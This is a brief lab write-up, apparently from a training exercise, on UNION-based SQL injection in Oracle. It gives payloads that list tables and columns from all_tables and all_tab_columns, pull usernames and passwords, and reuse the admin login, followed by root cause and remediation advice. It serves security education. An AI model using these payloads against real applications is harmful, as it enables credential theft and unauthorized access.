# SQL Injection Attack - Listing Database Contents on Oracle

## Vulnerability

SQL Injection

## Objective

Enumerate database tables and columns to extract sensitive user credentials.

## Discovery

The application was vulnerable to UNION-based SQL Injection.

Testing confirmed:

- SQL injection was possible.
- The query returned two columns.
- Text could be displayed in responses.

## Exploitation Steps

### Step 1 - Enumerate Tables

```sql
' UNION SELECT table_name,NULL
FROM all_tables--
```

This returned database table names.

### Step 2 - Identify User Table

Located a table containing user information.

Example:

```text
USERS_ABCDEF
```

### Step 3 - Enumerate Columns

```sql
' UNION SELECT column_name,NULL
FROM all_tab_columns
WHERE table_name='USERS_ABCDEF'--
```

Discovered columns containing usernames and passwords.

### Step 4 - Extract Data

```sql
' UNION SELECT
USERNAME_ABCDEF,
PASSWORD_ABCDEF
FROM USERS_ABCDEF--
```

Retrieved user credentials including the administrator account.

### Step 5 - Authenticate

Used the recovered administrator credentials to log into the application.

## Root Cause

User-controlled input was directly concatenated into SQL statements.

## Impact

An attacker could enumerate database structure and extract sensitive credentials.

## Severity

Critical

## Remediation

- Use parameterized queries.
- Avoid dynamic query construction.
- Limit database permissions.
- Restrict access to metadata tables.

## Key Takeaway

Successful SQL Injection attacks often follow a process of enumerating tables, identifying columns, and extracting sensitive data.
